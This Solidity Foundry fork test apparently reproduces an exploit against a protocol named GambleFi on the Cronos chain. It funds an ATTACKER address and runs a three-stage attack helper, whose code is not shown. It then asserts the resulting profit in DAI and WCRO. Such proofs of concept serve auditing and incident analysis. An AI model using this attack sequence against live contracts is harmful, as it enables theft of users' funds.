// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
import "forge-std/Test.sol";
import {GambleFiAttackHelper} from "../src/GambleFiAttackHelper.sol";
interface IERC20H { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
contract HelperForkTest is Test {
    address constant DAI=0xF2001B145b43032AAF5Ee2884e456CCd805F677D;
    address constant WCRO=0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant ATTACKER=address(0xA11CE);
    function setUp() public { vm.createSelectFork("https://cronos.drpc.org",113834900); }
    function test_helper_full_path() public {
        deal(DAI,ATTACKER,20e18);
        vm.startPrank(ATTACKER);
        GambleFiAttackHelper h=new GambleFiAttackHelper();
        IERC20H(DAI).approve(address(h),20e18);
        h.stage1(20e18,100);
        h.stage2(700); h.stage2(700);
        h.stage3(4000,100);
        vm.stopPrank();
        uint256 d=IERC20H(DAI).balanceOf(ATTACKER); uint256 w=IERC20H(WCRO).balanceOf(ATTACKER);
        emit log_named_uint("final_dai",d);
        emit log_named_uint("final_wcro",w);
        emit log_named_uint("profit_dai",d-20e18);
        assertApproxEqAbs(d-20e18,4194653749311519821,1e12);
        assertApproxEqAbs(w,76005952214327127353,1e18);
    }
}
